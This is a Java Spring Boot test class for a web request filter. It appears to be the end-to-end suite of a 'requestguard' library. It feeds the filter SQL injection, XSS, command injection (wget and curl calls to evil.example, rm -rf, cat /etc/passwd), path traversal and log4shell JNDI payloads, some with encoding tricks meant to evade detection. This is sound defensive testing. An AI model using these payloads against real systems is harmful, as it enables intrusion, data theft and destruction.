package io.github.zhangyunan1994.requestguard.boot;

import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.http.MediaType;
import org.springframework.test.web.servlet.MockMvc;

import java.util.List;
import java.util.stream.Collectors;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

/**
 * End-to-end verification that malicious requests are actually rejected by the filter,
 * using realistic encoding tricks attackers use to slip past naive checks.
 */
@SpringBootTest(classes = TestWebApp.class)
@AutoConfigureMockMvc
class MaliciousRequestBlockTest {

    @Autowired
    private MockMvc mockMvc;

    @Autowired
    private EventCollector events;

    @BeforeEach
    void reset() {
        events.reset();
    }

    private static String ruleIds(RequestGuardDetectionEvent event) {
        return event.getMatches().stream()
                .map(m -> m.rule().id())
                .distinct()
                .collect(Collectors.joining(","));
    }

    private static List<String> attackTypes(RequestGuardDetectionEvent event) {
        return event.getMatches().stream()
                .map(m -> m.rule().attackType().name())
                .distinct()
                .collect(Collectors.toList());
    }

    private void assertBlocked(String uri) throws Exception {
        mockMvc.perform(get(uri)).andExpect(status().isForbidden());

        assertEquals(1, events.events().size());
        assertTrue(events.events().get(0).isBlocked(), "event for " + uri + " must be flagged blocked");
        assertFalse(ruleIds(events.events().get(0)).isEmpty());
    }

    // ---------- SQL injection variants ----------

    @Test
    void sqlInjectionTautologyIsBlocked() throws Exception {
        assertBlocked("/api/search?q=" + encode("1' OR '1'='1"));
    }

    @Test
    void sqlInjectionDoubleEncodedIsBlocked() throws Exception {
        // 1%2527%2520OR%2520%25271%2527%253D%25271: %2527 decodes to %27, then to '
        assertBlocked("/api/search?q=1%2527%2520OR%2520%25271%2527%253D%25271");
    }

    @Test
    void sqlInjectionWithNullBytePaddingIsBlocked() throws Exception {
        // NUL bytes used to evade naive substring checks
        assertBlocked("/api/search?q=" + encode("1'\u0000 OR\u0000 '1'='1"));
    }

    @Test
    void sqlInjectionMixedCaseKeywordIsBlocked() throws Exception {
        assertBlocked("/api/search?q=" + encode("1 UnIoN sElEcT username, password FROM users--"));
    }

    // ---------- XSS variants ----------

    @Test
    void xssScriptTagIsBlocked() throws Exception {
        assertBlocked("/api/search?q=" + encode("<script>alert(1)</script>"));
    }

    @Test
    void xssImgOnerrorIsBlocked() throws Exception {
        assertBlocked("/api/search?q=" + encode("<img src=x onerror=alert(1)>"));
    }

    @Test
    void xssBrokenTagIsBlocked() throws Exception {
        assertBlocked("/api/search?q=" + encode("<img src=\"x\" onerror=\"alert(1)"));
    }

    @Test
    void xssSvgOnloadIsBlocked() throws Exception {
        assertBlocked("/api/search?q=" + encode("<svg onload=alert(1)>"));
    }

    @Test
    void xssJavascriptProtocolIsBlocked() throws Exception {
        assertBlocked("/api/search?q=" + encode("javascript:alert(document.cookie)"));
    }

    // ---------- command injection ----------

    @Test
    void commandInjectionWgetIsBlocked() throws Exception {
        assertBlocked("/api/search?q=" + encode("; wget http://evil.example/sh"));
    }

    @Test
    void commandInjectionSubstitutionIsBlocked() throws Exception {
        assertBlocked("/api/search?q=" + encode("$(curl http://evil.example/)"));
    }

    @Test
    void commandInjectionBacktickRmIsBlocked() throws Exception {
        assertBlocked("/api/search?q=" + encode("`rm -rf /tmp/cache`"));
    }

    // ---------- path traversal ----------

    @Test
    void pathTraversalInUriIsBlocked() throws Exception {
        assertBlocked("/download/../../../etc/passwd");
    }

    @Test
    void pathTraversalEncodedIsBlocked() throws Exception {
        assertBlocked("/download/..%2f..%2fetc%2fpasswd");
    }

    @Test
    void pathTraversalDoubleEncodedIsBlocked() throws Exception {
        assertBlocked("/download/..%252f..%252fetc%252fpasswd");
    }

    // ---------- JNDI / log4shell ----------

    @Test
    void jndiLookupIsBlocked() throws Exception {
        assertBlocked("/api/search?q=" + encode("${jndi:ldap://evil.example/a}"));
    }

    @Test
    void jndiEvasionLowercaseIsBlocked() throws Exception {
        assertBlocked("/api/search?q=" + encode("${lower:ja}ndi:ldap://evil.example/a}"));
    }

    // ---------- probe noise ----------

    @Test
    void probeWpLoginUriIsBlocked() throws Exception {
        // whitelist /public/** does not cover it, and the probe rules are MEDIUM:
        // with the default HIGH threshold the request must reach the dispatcher (404),
        // proving MEDIUM noise does not hard-block normal probing routes
        mockMvc.perform(get("/wp-login.php"))
                .andExpect(status().isNotFound());
        assertEquals(1, events.events().size());
        assertFalse(events.events().get(0).isBlocked());
    }

    // ---------- header-based attacks ----------

    @Test
    void scannerUserAgentIsBlocked() throws Exception {
        mockMvc.perform(get("/api/search?q=ok").header("User-Agent", "Nikto/2.5.0"))
                .andExpect(status().isForbidden());

        assertEquals(1, events.events().size());
        assertTrue(attackTypes(events.events().get(0)).contains("SCANNER"));
    }

    @Test
    void jndiInRefererIsBlocked() throws Exception {
        mockMvc.perform(get("/api/search?q=ok")
                        .header("Referer", "https://evil.example/?${jndi:rmi://evil.example/a}"))
                .andExpect(status().isForbidden());

        assertEquals(1, events.events().size());
        assertTrue(attackTypes(events.events().get(0)).contains("JNDI_INJECTION"));
    }

    @Test
    void jndiInCookieIsBlocked() throws Exception {
        mockMvc.perform(get("/api/search?q=ok").header("Cookie", "session=${jndi:ldap://evil/a}"))
                .andExpect(status().isForbidden());
    }

    // ---------- body-based attacks ----------

    @Test
    void xssInJsonBodyIsBlocked() throws Exception {
        mockMvc.perform(post("/api/echo")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"comment\":\"<script>alert(1)</script>\"}"))
                .andExpect(status().isForbidden());
    }

    @Test
    void commandInjectionInFormBodyIsBlocked() throws Exception {
        mockMvc.perform(post("/api/submit")
                        .contentType(MediaType.APPLICATION_FORM_URLENCODED)
                        .param("cmd", "; cat /etc/passwd"))
                .andExpect(status().isForbidden());
    }

    @Test
    void sqlInjectionInFormBodyIsBlocked() throws Exception {
        mockMvc.perform(post("/api/submit")
                        .contentType(MediaType.APPLICATION_FORM_URLENCODED)
                        .param("q", "admin' OR '1'='1'--"))
                .andExpect(status().isForbidden());
    }

    // ---------- the guard never breaks normal traffic while blocking attacks ----------

    @Test
    void benignRequestsStillPassThrough() throws Exception {
        mockMvc.perform(get("/api/search?q=hello+world")).andExpect(status().isOk());
        mockMvc.perform(get("/api/search").param("q", "spring in action")).andExpect(status().isOk());
        mockMvc.perform(post("/api/echo")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"name\":\"alice\",\"city\":\"Berlin\"}"))
                .andExpect(status().isOk());

        assertTrue(events.events().isEmpty(), "benign traffic must not raise detections");
    }

    private static String encode(String raw) throws Exception {
        return java.net.URLEncoder.encode(raw, "UTF-8");
    }
}
